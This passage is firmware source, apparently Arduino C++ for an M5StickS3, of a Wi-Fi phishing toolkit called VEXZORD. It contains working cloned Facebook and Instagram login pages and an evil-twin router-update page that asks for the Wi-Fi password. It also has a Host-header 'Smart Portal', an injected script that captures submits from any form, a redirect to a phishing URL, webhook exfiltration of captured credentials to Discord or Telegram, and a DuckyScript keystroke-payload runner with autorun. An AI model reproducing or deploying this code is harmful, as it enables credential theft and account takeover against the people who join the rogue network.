       "var t='<table class=ntbl><tr><td><b>Kind</b></td><td><b>Name / Addr</b></td><td><b>RSSI avg</b></td>"
       "<td><b>Adverts</b></td><td><b>Age</b></td></tr>';"
       "rows.forEach(x=>{t+='<tr><td>'+(x.tracker?'&#128128; ':'')+bleEsc(x.kind)+'</td><td>'"
       "+bleEsc(x.name||x.addr)+'<br><span style=\"color:var(--mut)\">'+bleEsc(x.addr)+'</span></td><td>'"
       "+x.rssi_avg+' dB</td><td>'+x.adv_count+'</td><td>'+x.age_sec+'s</td></tr>';});"
       "l.innerHTML=rows.length+' of '+bleDevs.length+' advertisers<br>'+t;}"
       "function bleExportCsv(){if(!bleDevs.length){alert('Load advertisers first');return false;}"
       "var q=function(v){return '\"'+String(v==null?'':v).replace(/\"/g,'\"\"')+'\"';};"
       "var head='addr,name,kind,tracker,connectable,rssi,rssi_min,rssi_max,rssi_avg,adv_count,first_seen_ms,last_seen_ms,age_sec,company_id,mfg_type,appearance,tx_power,service_uuids';"
       "var body=head+'\\n'+bleDevs.map(x=>[x.addr,x.name,x.kind,x.tracker,x.connectable,x.rssi,x.rssi_min,"
       "x.rssi_max,x.rssi_avg,x.adv_count,x.first_seen_ms,x.last_seen_ms,x.age_sec,x.company_id,x.mfg_type,"
       "x.appearance,x.tx_power,(x.service_uuids||[]).join(' ')].map(q).join(',')).join('\\n');"
       "var a=document.createElement('a');a.href=URL.createObjectURL(new Blob([body],{type:'text/csv'}));"
       "a.download='vexzord-ble-crypt.csv';a.click();URL.revokeObjectURL(a.href);return false;}";
  h += "function dkP(u,b){return fetch(u,{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:b});}";
  h += "function dkE(o){return Object.keys(o).map(k=>encodeURIComponent(k)+'='+encodeURIComponent(o[k])).join('&');}";
  h += "function dkRun(){dkP('/duck/run',dkE({script:document.getElementById('ds').value})).then(dkPoll);}";
  h += "function dkStop(){fetch('/duck/stop').then(dkPoll);}";
  h += "function dkRunS(){var n=document.getElementById('dsel').value;if(n)fetch('/duck/runsaved?name='+encodeURIComponent(n)).then(dkPoll);}";
  h += "function dkSav(){var n=document.getElementById('dnm').value||'payload';dkP('/duck/save',dkE({name:n,script:document.getElementById('ds').value})).then(()=>dkLst());}";
  h += "function dkDel(){var n=document.getElementById('dsel').value;if(n&&confirm('Delete '+n+'?'))fetch('/duck/del?name='+encodeURIComponent(n)).then(()=>dkLst());}";
  h += "function dkLd(){var n=document.getElementById('dsel').value;if(n)fetch('/duck/load?name='+encodeURIComponent(n)).then(r=>r.text()).then(t=>{document.getElementById('ds').value=t;});}";
  h += "function dkLst(){fetch('/duck/list').then(r=>r.json()).then(a=>{var s=document.getElementById('dsel');if(!s)return;s.innerHTML='';a.forEach(n=>{var o=document.createElement('option');o.value=o.textContent=n;s.appendChild(o);});});}";
  h += "function dkPoll(){fetch('/duck/status').then(r=>r.json()).then(j=>{"
       "var d=document.getElementById('dst'),o=document.getElementById('ddot');if(!d||!o)return;"
       "d.textContent=j.busy?'Running '+j.done+'/'+j.total:'Idle';"
       "o.className='dot'+(j.busy?' run':'');});}";
  h += "function poll(){fetch('/api/status').then(r=>r.json()).then(d=>{"
       "var $=function(i){return document.getElementById(i);};"
       "if($('sv'))$('sv').textContent=d.captures;"
       "if($('sc'))$('sc').textContent=d.clients;"
       "if($('sb2'))$('sb2').textContent=d.bat+'%';"
       "if($('sh'))$('sh').textContent=Math.floor(d.heap/1024)+'K';"
       "if($('sch'))$('sch').textContent=d.ch;"
       "if($('sysheap')&&d.heap_min!=null)$('sysheap').textContent=Math.floor(d.heap/1024)+'K / '+Math.floor(d.heap_min/1024)+'K';"
       "if($('syspsram')&&d.psram_free!=null)$('syspsram').textContent=Math.floor(d.psram_free/1024)+'K / '+Math.floor(d.psram_total/1024)+'K';"
       "if(d.ambient_on!=null)ambShow(d.ambient_on);"
       "}).catch(()=>{});}";
  h += "try{var _f=document.getElementById('f'),_q=sessionStorage.getItem('vexflt');"
       "if(_f&&_q)_f.value=_q;}catch(e){}"
       "try{var _s=+sessionStorage.getItem('vexsize');"
       "if(_s&&[10,25,50,9999].indexOf(_s)>=0)capSize=_s;}catch(e){}"
       "var _ps=document.getElementById('psize');if(_ps)_ps.value=String(capSize);flt();";
  h += "dkLst();dkPoll();setInterval(dkPoll,2000);";
  h += "evtPoll();setInterval(evtPoll,5000);";
  if (autoRefresh > 0) h += "setInterval(poll," + String(autoRefresh * 1000) + ");";
  else h += "setInterval(poll,10000);";
  h += "</script>";
  h += "</div></body></html>";
  return h;
}

// -------- Settings page (/settings) --------

// Render the web configuration form with the current values filled in.
// `saved` highlights that a POST just applied.
String settingsPage(bool saved) {
  String css =
    ":root{--bg:#0d0708;--card:#1a1012;--line:#3a1c1e;--txt:#e9e2e2;--mut:#b09a9a;--accent:#c01818;--ok:#30a36c}"
    "*{box-sizing:border-box}"
    "body{margin:0;background:var(--bg);color:var(--txt);font-family:-apple-system,Segoe UI,Roboto,Helvetica,Arial,sans-serif;line-height:1.5}"
    ".top{background:linear-gradient(90deg,#3a0607,#b11212);padding:18px 20px;position:relative;border-bottom:3px solid #6e0a0a}"
    ".top::after{content:'';position:absolute;left:0;right:0;top:100%;height:16px;z-index:5;background:radial-gradient(10px 15px at 14px 0,#9e0f0f 58%,transparent 60%) repeat-x;background-size:46px 16px}"
    ".top h1{margin:0;font-size:20px}.top p{margin:3px 0 0;color:#f0c9c9;font-size:13px}"
    ".wrap{max-width:680px;margin:0 auto;padding:16px}"
    ".card{background:var(--card);border:1px solid var(--line);border-radius:12px;padding:16px;margin:0 0 16px}"
    ".sec{display:flex;align-items:center;gap:8px;font-size:12px;text-transform:uppercase;letter-spacing:.6px;"
    "color:#ff8a8a;font-weight:700;margin:0 0 14px;padding:0 0 10px;border-bottom:1px solid var(--line)}"
    ".row{margin:0 0 14px}.row:last-child{margin-bottom:0}"
    "label{display:block;color:var(--mut);font-size:12px;text-transform:uppercase;letter-spacing:.5px;margin:0 0 6px}"
    "input[type=text],input[type=password],input[type=number],select{width:100%;padding:10px 12px;border-radius:10px;"
    "border:1px solid var(--line);background:#10131a;color:var(--txt);font-size:15px}"
    ".chk{display:flex;align-items:center;gap:10px;color:var(--txt);font-size:15px}"
    ".chk input{width:18px;height:18px;flex:none}"
    ".chk .sub{display:block;color:var(--mut);font-size:12px;text-transform:none;letter-spacing:0}"
    ".range{display:flex;align-items:center;gap:12px}.range input[type=range]{flex:1;accent-color:var(--accent)}"
    ".vv{min-width:46px;text-align:right;color:#ff8a8a;font-weight:700}"
    ".btn{display:inline-block;padding:10px 16px;border-radius:10px;border:1px solid var(--line);background:var(--card);"
    "color:var(--txt);text-decoration:none;font-size:15px;cursor:pointer}"
    ".btn.primary{background:var(--accent);border-color:var(--accent);color:#fff}"
    ".bar{display:flex;gap:10px;margin:0 0 20px}"
    ".saved{background:rgba(48,163,108,.15);border:1px solid var(--ok);color:#8ff0c4;border-radius:10px;padding:10px 14px;margin:0 0 16px;font-size:14px}"
    ".hint{color:var(--mut);font-size:12px;margin:4px 0 0}"
    ".status{display:flex;flex-wrap:wrap;gap:10px}"
    ".scell{flex:1;min-width:120px;background:#10131a;border:1px solid var(--line);border-radius:10px;padding:10px 12px}"
    ".scell .k{color:var(--mut);font-size:11px;text-transform:uppercase;letter-spacing:.5px}"
    ".scell .v{font-size:17px;font-weight:700;margin-top:3px}";

  auto opt = [](int v, int cur, const char* label) -> String {
    return "<option value=\"" + String(v) + "\"" + (v == cur ? " selected" : "") + ">" + String(label) + "</option>";
  };

  // Read-only device-status figures for the panel at the bottom.
  size_t fsUsed = LittleFS.usedBytes();
  size_t fsTot  = LittleFS.totalBytes();
  String fsStr  = fsTot ? (String((unsigned long)(fsUsed / 1024)) + " / " + String((unsigned long)(fsTot / 1024)) + " KB")
                        : "n/a";

  return
    "<!DOCTYPE html><html lang=\"en\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>" + attrEsc(cfgSsid) + " :: Settings</title><style>" + css + "</style></head><body>"
    "<div class=\"top\"><h1>&#9881;&#65039; Settings</h1><p>VEXZORD &middot; M5StickS3 configuration</p></div>"
    "<div class=\"wrap\">"
    + String(saved ? "<div class=\"saved\">\xE2\x9C\x93 Settings saved.</div>" : "") +
    "<form method=\"POST\" action=\"/settings\">"

    // --- Portal ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128246; Portal</div>"
    "<div class=\"row\"><label>AP name (SSID)</label>"
    "<input type=\"text\" name=\"ssid\" maxlength=\"31\" value=\"" + attrEsc(cfgSsid) + "\">"
    "<p class=\"hint\">Changing this restarts the access point and disconnects clients.</p></div>"
    "<div class=\"row\"><label>Dashboard auto-refresh (seconds, 0 = off)</label>"
    "<input type=\"number\" name=\"refresh\" min=\"0\" max=\"120\" value=\"" + String(autoRefresh) + "\">"
    "<p class=\"hint\">How often the /admin dashboard reloads itself in the browser.</p></div>"
    "<div class=\"row\"><label>Captive portal template</label><select name=\"ptpl\">"
    + opt(0, portalTemplate, PORTAL_TPL_NAMES[0]) + opt(1, portalTemplate, PORTAL_TPL_NAMES[1])
    + opt(2, portalTemplate, PORTAL_TPL_NAMES[2]) + opt(3, portalTemplate, PORTAL_TPL_NAMES[3])
    + opt(4, portalTemplate, PORTAL_TPL_NAMES[4]) + opt(5, portalTemplate, PORTAL_TPL_NAMES[5])
    + opt(6, portalTemplate, PORTAL_TPL_NAMES[6]) + opt(7, portalTemplate, PORTAL_TPL_NAMES[7]) +
    "</select><p class=\"hint\">The login page shown to victims who join the Wi-Fi.</p></div>"
    "</div>"

    // --- WiFi Duck ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128038; WiFi Duck</div>"
    "<div class=\"row\"><label>Duck AP name (SSID)</label>"
    "<input type=\"text\" name=\"dssid\" maxlength=\"31\" value=\"" + attrEsc(duckSsid) + "\"></div>"
    "<div class=\"row\"><label>Duck AP password (WPA2, min 8 chars)</label>"
    "<input type=\"text\" name=\"dpass\" maxlength=\"31\" value=\"" + attrEsc(duckPass) + "\">"
    "<p class=\"hint\">Connect to this network, then open the panel to write and run DuckyScript.</p></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"dauto\" " + String(duckAutorun ? "checked" : "") + ">"
    "<span>Auto-exec default payload on Duck start<span class=\"sub\">Runs the saved <code>payload</code> the instant the WiFi Duck is started.</span></span></div>"
    "</div>"

    // --- Display ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128421;&#65039; Display</div>"
    "<div class=\"row\"><label>Screen brightness</label><select name=\"bright\">"
    + opt(0, brightLevel, "1 - Low") + opt(1, brightLevel, "2 - Medium") + opt(2, brightLevel, "3 - High") +
    "</select></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"flip\" " + String(screenRot == 1 ? "checked" : "") + ">"
    "<span>Flip screen 180&deg;<span class=\"sub\">For wearing/holding the device the other way up.</span></span></div>"
    "</div>"

    // --- Audio & feedback ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128266; Audio &amp; feedback</div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"beep\" " + String(soundOn ? "checked" : "") + ">"
    "<span>Beep on capture / boot</span></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"laugh\" " + String(laughOn ? "checked" : "") + ">"
    "<span>Evil laugh on each capture<span class=\"sub\">Plays the synthesized cackle whenever a new credential is captured.</span></span></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"ambient\" " + String(ambientOn ? "checked" : "") + ">"
    "<span>Macabre ambient soundtrack<span class=\"sub\">Sparse low organ/bell loop in the background. Pauses for the laugh, IR learn and Duck runs; also toggleable on the LCD and dashboard.</span></span></div>"
    "<div class=\"row\"><label>Speaker volume</label>"
    "<div class=\"range\"><input type=\"range\" name=\"vol\" min=\"0\" max=\"100\" value=\"" + String(spkVol) + "\" "
    "oninput=\"document.getElementById('vv').textContent=this.value+'%'\">"
    "<span id=\"vv\" class=\"vv\">" + String(spkVol) + "%</span></div>"
    "<p class=\"hint\">Keep at or below 75% on battery (M5Stack guidance for the ES8311 amp).</p></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"led\" " + String(ledBlinkOn ? "checked" : "") + ">"
    "<span>LED blink on capture<span class=\"sub\">The M5StickS3 has no user LED &mdash; effective only with an external LED on LED_PIN.</span></span></div>"
    "</div>"

    // --- Security ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128272; Security</div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"auth\" " + String(authOn ? "checked" : "") + ">"
    "<span>Require login for this dashboard</span></div>"
    "<div class=\"row\"><label>Login user</label>"
    "<input type=\"text\" name=\"auser\" maxlength=\"31\" value=\"" + attrEsc(adminUser) + "\"></div>"
    "<div class=\"row\"><label>Login password</label>"
    "<input type=\"password\" name=\"apass\" maxlength=\"31\" value=\"" + attrEsc(adminPass) + "\">"
    "<div class=\"chk\" style=\"margin-top:8px\"><input type=\"checkbox\" "
    "onclick=\"var p=document.getElementsByName('apass')[0];p.type=this.checked?'text':'password'\">"
    "<span>Show password</span></div>"
    "<p class=\"hint\">You will be asked to log in again after changing credentials.</p></div>"
    "</div>"

    // --- STA uplink + webhook ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128225; Webhook exfil</div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"whon\" " + String(webhookOn ? "checked" : "") + ">"
    "<span>Enable webhook (POST each capture to a remote URL)<span class=\"sub\">Requires an upstream Wi-Fi connection (AP+STA mode).</span></span></div>"
    "<div class=\"row\"><label>Upstream Wi-Fi SSID</label>"
    "<input type=\"text\" name=\"stassid\" maxlength=\"31\" value=\"" + attrEsc(staSSID) + "\">"
    "<p class=\"hint\">The Wi-Fi network with internet access the device will connect to as a station.</p></div>"
    "<div class=\"row\"><label>Upstream Wi-Fi password</label>"
    "<input type=\"password\" name=\"stapass\" maxlength=\"63\" value=\"" + attrEsc(staPass) + "\">"
    "<div class=\"chk\" style=\"margin-top:8px\"><input type=\"checkbox\" "
    "onclick=\"var p=document.getElementsByName('stapass')[0];p.type=this.checked?'text':'password'\">"
    "<span>Show password</span></div></div>"
    "<div class=\"row\"><label>Webhook URL (Discord / Telegram / custom)</label>"
    "<input type=\"text\" name=\"whurl\" maxlength=\"255\" value=\"" + attrEsc(webhookUrl) + "\">"
    "<p class=\"hint\">Discord: paste the channel webhook URL. Telegram: use https://api.telegram.org/bot&lt;TOKEN&gt;/sendMessage?chat_id=&lt;ID&gt;</p></div>"
    "<div class=\"row\"><label>STA status</label>"
    "<div style=\"color:" + String(staConnected ? "var(--ok)" : "#ff8a8a") + ";font-weight:700\">"
    + String(staConnected ? "&#9989; Connected" : "&#10060; Not connected") + "</div></div>"
    "</div>"

    // --- Post-Connection Escalation ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#127919; Post-Connection</div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"smartportal\" " + String(smartPortal ? "checked" : "") + ">"
    "<span>Smart Portal<span class=\"sub\">Auto-detect victim's target domain (Host header) and serve a matching phishing template.</span></span></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"jsinject\" " + String(jsInject ? "checked" : "") + ">"
    "<span>JS Form Inject<span class=\"sub\">Silently inject a form-capture script into every portal page; grabs credentials from any &lt;form&gt; submit.</span></span></div>"
    "<div class=\"row chk\"><input type=\"checkbox\" name=\"evilredir\" " + String(evilRedirect ? "checked" : "") + ">"
    "<span>Evil Redirect<span class=\"sub\">302-redirect all victim HTTP requests to a custom URL (excludes admin/API paths).</span></span></div>"
    "<div class=\"row\"><label>Redirect URL</label>"
    "<input type=\"text\" name=\"redirurl\" maxlength=\"255\" value=\"" + attrEsc(redirectUrl) + "\">"
    "<p class=\"hint\">Target URL for Evil Redirect (e.g. https://example.com/phish). Only used when Evil Redirect is enabled.</p></div>"
    "</div>"

    "<div class=\"bar\"><button class=\"btn primary\" type=\"submit\">&#128190; Save</button>"
    "<a class=\"btn\" href=\"/admin\">Back</a></div>"
    "</form>"

    // --- Device status (read-only) ---
    "<div class=\"card\">"
    "<div class=\"sec\">&#128202; Device status</div>"
    "<div class=\"status\">"
    "<div class=\"scell\"><div class=\"k\">Battery</div><div class=\"v\">" + String(getBatteryPct()) + "%</div></div>"
    "<div class=\"scell\"><div class=\"k\">Uptime</div><div class=\"v\">" + fmtUptime(millis()) + "</div></div>"
    "<div class=\"scell\"><div class=\"k\">Free heap</div><div class=\"v\">" + String(ESP.getFreeHeap() / 1024) + " KB</div></div>"
    "<div class=\"scell\"><div class=\"k\">Flash used</div><div class=\"v\">" + fsStr + "</div></div>"
    "<div class=\"scell\"><div class=\"k\">Captures (lifetime)</div><div class=\"v\">" + String(capcount) + "</div></div>"
    "<div class=\"scell\"><div class=\"k\">Board</div><div class=\"v\">M5StickS3</div></div>"
    "</div></div>"

    "</div></body></html>";
}

// Apply a POSTed settings form: update globals and persist. Returns true if
// the live AP needs restarting (SSID changed) -- the caller does that AFTER
// sending the response so the reply still reaches the client.
bool applySettings() {
  String newSsid = webServer.arg("ssid");
  newSsid = newSsid.substring(0, 31);
  bool ssidChanged = (newSsid.length() > 0 && newSsid != cfgSsid);
  if (newSsid.length() > 0) cfgSsid = newSsid;

  autoRefresh = (uint8_t)constrain(webServer.arg("refresh").toInt(), 0, 120);
  portalTemplate = (uint8_t)constrain(webServer.arg("ptpl").toInt(), 0, PORTAL_TPL_COUNT - 1);
  brightLevel = (uint8_t)constrain(webServer.arg("bright").toInt(), 0, 2);
  spkVol      = (uint8_t)constrain(webServer.arg("vol").toInt(), 0, 100);
  soundOn    = webServer.hasArg("beep");
  laughOn    = webServer.hasArg("laugh");
  ambientOn  = webServer.hasArg("ambient");
  if (!ambientOn || !soundOn) ambientStop();
  ledBlinkOn = webServer.hasArg("led");
  authOn     = webServer.hasArg("auth");

  // Screen rotation: the "flip" checkbox selects 1 (flipped) vs 3 (normal).
  uint8_t newRot = webServer.hasArg("flip") ? 1 : 3;
  bool rotChanged = (newRot != screenRot);
  screenRot = newRot;

  String u = webServer.arg("auser"); u = u.substring(0, 31);
  String p = webServer.arg("apass"); p = p.substring(0, 31);
  if (u.length() > 0) adminUser = u;
  adminPass = p;

  // WiFi Duck AP settings
  String ds = webServer.arg("dssid"); ds = ds.substring(0, 31);
  String dp = webServer.arg("dpass"); dp = dp.substring(0, 31);
  if (ds.length() > 0) duckSsid = ds;
  if (dp.length() >= 8) duckPass = dp;     // keep the old one if too short for WPA2
  duckAutorun = webServer.hasArg("dauto");

  // STA uplink + webhook exfil
  bool oldWhOn = webhookOn;
  String oldStaSSID = staSSID;
  webhookOn = webServer.hasArg("whon");
  staSSID   = webServer.arg("stassid"); staSSID = staSSID.substring(0, 31);
  staPass   = webServer.arg("stapass"); staPass = staPass.substring(0, 63);
  webhookUrl = webServer.arg("whurl");  webhookUrl = webhookUrl.substring(0, 255);
  bool staChanged = (webhookOn != oldWhOn || staSSID != oldStaSSID);
  if (staChanged && portalStarted) {
    if (webhookOn && staSSID.length() > 0) {
      staConnect();
    } else {
      staDisconnect();
    }
  }

  // Post-connection escalation toggles
  smartPortal  = webServer.hasArg("smartportal");
  jsInject     = webServer.hasArg("jsinject");
  evilRedirect = webServer.hasArg("evilredir");
  String rurl  = webServer.arg("redirurl"); rurl = rurl.substring(0, 255);
  if (rurl.length() > 0) redirectUrl = rurl;

  applyBrightness();
  applyVolume();
  if (rotChanged) {
    M5.Display.setRotation(screenRot);
    previous = -1;  // force a full dashboard repaint on the next loop tick
  }
  saveSettings();
  return ssidChanged && portalStarted;
}
 
// Serve the captive-portal login page the operator selected. 0 = the built-in
// Facebook page below; 1..4 = the ready-made templates in templates.h.
String templateByIndex(int idx) {
  switch (idx) {
    case 1:  return String(TPL_GOOGLE);
    case 2:  return String(TPL_MICROSOFT);
    case 3:  return String(TPL_STARLINK);
    case 4:  return String(TPL_AMAZON);
    case 5:  return tplInstagram();
    case 6:  return String(TPL_WINUPDATE);
    case 7:  return String(TPL_CHROMEUPDATE);
    default: return tplFacebook();
  }
}

// Smart Portal: detect the requested domain from the Host header and serve
// the template whose brand matches. Falls back to the operator-selected default.
int smartTemplateForHost(const String &host) {
  String h = host; h.toLowerCase();
  if (h.indexOf("google") >= 0 || h.indexOf("gmail") >= 0 || h.indexOf("youtube") >= 0)   return 1;
  if (h.indexOf("microsoft") >= 0 || h.indexOf("outlook") >= 0 || h.indexOf("live") >= 0 || h.indexOf("office") >= 0) return 2;
  if (h.indexOf("starlink") >= 0) return 3;
  if (h.indexOf("amazon") >= 0 || h.indexOf("aws") >= 0)   return 4;
  if (h.indexOf("instagram") >= 0 || h.indexOf("ig.") >= 0) return 5;
  if (h.indexOf("facebook") >= 0 || h.indexOf("fb.") >= 0 || h.indexOf("meta.") >= 0) return 0;
  if (h.indexOf("update") >= 0 || h.indexOf("download") >= 0) return 6;
  return -1;
}

// JS Inject: a tiny form-capture script that hooks all <form> submits and
// POSTs the data to /post (our capture endpoint) before allowing the submit.
static const char JS_INJECT_SNIPPET[] =
  "<script>"
  "document.addEventListener('submit',function(e){"
    "var f=e.target,d=new FormData(f);"
    "if(!f.action||f.action.indexOf('/post')<0){"
      "var x=new XMLHttpRequest();"
      "x.open('POST','/post',true);"
      "x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');"
      "var p=[];d.forEach(function(v,k){p.push(encodeURIComponent(k)+'='+encodeURIComponent(v))});"
      "x.send(p.join('&'));"
    "}"
  "},true);"
  "</script>";

String injectJs(const String &page) {
  if (!jsInject) return page;
  int pos = page.lastIndexOf("</body>");
  if (pos < 0) pos = page.lastIndexOf("</html>");
  if (pos < 0) return page + String(JS_INJECT_SNIPPET);
  return page.substring(0, pos) + String(JS_INJECT_SNIPPET) + page.substring(pos);
}

String index() {
  String page;
  if (smartPortal) {
    String host = webServer.hostHeader();
    int tpl = smartTemplateForHost(host);
    page = (tpl >= 0) ? templateByIndex(tpl) : templateByIndex(portalTemplate);
  } else {
    page = templateByIndex(portalTemplate);
  }
  return injectJs(page);
}

String tplFacebook() {
  String htmlContent = "<!DOCTYPE html><html lang=\"pt-br\"><head>"
    "<meta charset=\"UTF-8\">"
    "<meta http-equiv=\"X-UA-Compatible\" content=\"IE=edge\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<style>"
    "@charset \"utf-8\";"
    "* {box-sizing: border-box;text-decoration: none;}"
    "body {display: flex;flex-direction: row;justify-content: center;align-items: center;margin-top: 40px;font-family: Helvetica, sans-serif;background: #F3F2F2;}"
    "div#corpo h1 {text-align: center;color: #4169e1;font-size: 50px;}"
    "div#login {border-radius: 6px;width: 350px;box-shadow: 0 2px 4px rgba(0 ,0 ,0 ,0.3), 0 8px 16px rgba(0 ,0 ,0 ,0.3);}"
    "div#login form {width: 100px 100px;padding: 16px;background-color: white;border-radius: 8px;}"
    "div#login a {padding-left: 80px;margin-top: 16px;display: block;}"
    "div#login p {text-align: center;font-size: 16px;margin-top: 5px;}"
    "div#login input {width: 100%;margin-bottom: 10px;padding: 16px;border-radius: 6px;border: 1px solid #c3c5c9;}"
    "div#login input[placeholder] {font-size: 16px;opacity: 50%;}"
    "div#login button {background-color: #4169e1;border-radius: 8px;border: 1px solid white;width: 100%;padding: 15px;color: white;font-family: Helvetica, sans-serif;font-size: 16px;font-weight: bold;cursor: pointer;}"
    "</style>"
    "<link rel=\"shortcut icon\" href=\"favicon.ico\" type=\"image/x-icon\">"
    "<title>Facebook</title>"
    "</head>"
    "<body>"
    "<div id=\"corpo\">"
    "<h1>facebook</h1>"
    "<div id=\"login\">"
    "<form name=\"login-form\" method=\"POST\" action=\"/post\">"
    "<p>Entrar no Facebook</p>"
    "<input type=\"email\" autocomplete=\"email\" name=\"email\" id=\"email\" placeholder=\"Email ou telefone\" required>"
    "<input type=\"password\" name=\"password\" id=\"password\" placeholder=\"Senha\" required>"
    "<button type=\"submit\" name=\"submit\" id=\"submit\">Entrar</button>"
    "<a href=\"#\">Esqueceu a senha?</a>"
    "</form>"
    "</div>"
    "</div>"
    "</body>"
    "</html>";
 
  return htmlContent;
}

// Instagram login page. The "Entrar com o Facebook" button points at /facebook,
// which reuses the existing Facebook page (tplFacebook) -- both submit to /post,
// so either path feeds the same capture pipeline.
String tplInstagram() {
  return
    "<!DOCTYPE html><html lang=\"pt-br\"><head><meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>Instagram</title><style>"
    "*{box-sizing:border-box;font-family:-apple-system,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;margin:0}"
    "body{background:#fafafa;display:flex;flex-direction:column;align-items:center;padding:34px 16px;color:#262626}"
    ".card{width:100%;max-width:350px;background:#fff;border:1px solid #dbdbdb;border-radius:3px;padding:38px 40px 22px;text-align:center}"
    ".logo{font-family:'Segoe Script',cursive;font-size:44px;margin:6px 0 30px;font-weight:500}"
    "input{width:100%;padding:10px 9px;margin:4px 0;background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:13px}"
    "input:focus{outline:none;border-color:#a8a8a8}"
    "button.in{width:100%;margin-top:10px;background:#0095f6;color:#fff;border:0;border-radius:8px;padding:8px;font-size:14px;font-weight:600;cursor:pointer}"
    ".div{display:flex;align-items:center;margin:18px 0}.div span{flex:1;height:1px;background:#dbdbdb}"
    ".div b{margin:0 18px;color:#8e8e8e;font-size:13px;font-weight:600}"
    ".fb{display:inline-flex;align-items:center;gap:8px;color:#385185;font-weight:600;font-size:14px;text-decoration:none}"
    ".fb svg{width:16px;height:16px}"
    ".forgot{display:block;margin-top:14px;color:#00376b;font-size:12px;text-decoration:none}"
    ".foot{width:100%;max-width:350px;background:#fff;border:1px solid #dbdbdb;border-radius:3px;margin-top:10px;padding:18px;text-align:center;font-size:14px}"
    ".foot a{color:#0095f6;font-weight:600;text-decoration:none}"
    "</style></head><body>"
    "<div class=\"card\">"
    "<div class=\"logo\">Instagram</div>"
    "<form method=\"POST\" action=\"/post\">"
    "<input type=\"text\" name=\"email\" placeholder=\"Telefone, nome de usu&aacute;rio ou e-mail\" required autofocus>"
    "<input type=\"password\" name=\"password\" placeholder=\"Senha\" required>"
    "<button class=\"in\" type=\"submit\">Entrar</button>"
    "</form>"
    "<div class=\"div\"><span></span><b>OU</b><span></span></div>"
    "<a class=\"fb\" href=\"/facebook\">"
    "<svg viewBox=\"0 0 24 24\" fill=\"#385185\"><path d=\"M24 12.07C24 5.4 18.63 0 12 0S0 5.4 0 12.07c0 6 4.39 10.97 10.13 11.87v-8.4H7.08v-3.47h3.05V9.41c0-3.02 1.79-4.69 4.53-4.69 1.31 0 2.68.24 2.68.24v2.97h-1.51c-1.49 0-1.96.93-1.96 1.89v2.25h3.33l-.53 3.47h-2.8v8.4C19.61 23.04 24 18.07 24 12.07\"/></svg>"
    "Entrar com o Facebook</a>"
    "<a class=\"forgot\" href=\"/facebook\">Esqueceu a senha?</a>"
    "</div>"
    "<div class=\"foot\">N&atilde;o tem uma conta? <a href=\"/facebook\">Cadastre-se</a></div>"
    "</body></html>";
}

// Victim-facing page for EVIL TWIN mode: looks like a router security/firmware
// update that needs the Wi-Fi password to "reconnect". The cloned network name
// is shown prominently to build trust. Submits to /post (same capture path, so
// the evil laugh fires on capture); the hidden field tags it as a Wi-Fi key.
String twinIndex() {
  String net = attrEsc(twinSSID);
  return
    "<!DOCTYPE html><html lang=\"pt-br\"><head>"
    "<meta charset=\"UTF-8\">"
    "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">"
    "<title>Atualiza&ccedil;&atilde;o do Roteador</title>"
    "<style>"
    "*{box-sizing:border-box;margin:0;padding:0;font-family:'Segoe UI',Roboto,Helvetica,Arial,sans-serif}"
    "body{min-height:100vh;display:flex;align-items:center;justify-content:center;background:linear-gradient(160deg,#eaf1fb,#d7e3f5);color:#1c2733;padding:18px}"
    ".card{background:#fff;width:100%;max-width:400px;border-radius:16px;overflow:hidden;box-shadow:0 12px 34px rgba(20,50,90,.18)}"
    ".top{background:linear-gradient(135deg,#17508f,#2f74c0);color:#fff;padding:22px 24px;text-align:center}"
    ".top .ico{width:54px;height:54px;margin:0 auto 10px;display:block}"
    ".top h1{font-size:18px;font-weight:700}"
    ".top p{font-size:12.5px;opacity:.9;margin-top:4px}"
    ".bd{padding:22px 24px}"
    ".net{display:flex;align-items:center;gap:10px;background:#f1f6fd;border:1px solid #d9e6f6;border-radius:10px;padding:11px 13px;margin-bottom:16px}"
    ".net .k{font-size:11px;color:#6b7a8c;text-transform:uppercase;letter-spacing:.5px}"
    ".net .v{font-size:15px;font-weight:700;color:#17508f;word-break:break-all}"
    ".note{font-size:13.5px;color:#55616e;line-height:1.5;margin-bottom:18px}"
    "label{display:block;font-size:12.5px;color:#55616e;margin-bottom:6px;font-weight:600}"
    "input{width:100%;padding:14px;border-radius:9px;border:1px solid #c6d2e0;font-size:16px;margin-bottom:16px}"
    "input:focus{outline:none;border-color:#2f74c0;box-shadow:0 0 0 3px rgba(47,116,192,.15)}"
    "button{width:100%;padding:14px;border:0;border-radius:9px;background:#17508f;color:#fff;font-size:15px;font-weight:700;cursor:pointer}"
    "button:hover{background:#123f70}"
    ".sec{display:flex;align-items:center;justify-content:center;gap:6px;margin-top:14px;font-size:11.5px;color:#8a97a5}"
    "</style></head><body>"
    "<div class=\"card\">"
    "<div class=\"top\">"
    "<svg class=\"ico\" viewBox=\"0 0 64 64\" fill=\"none\">"
    "<rect x=\"8\" y=\"34\" width=\"48\" height=\"20\" rx=\"4\" fill=\"#fff\" opacity=\".92\"/>"
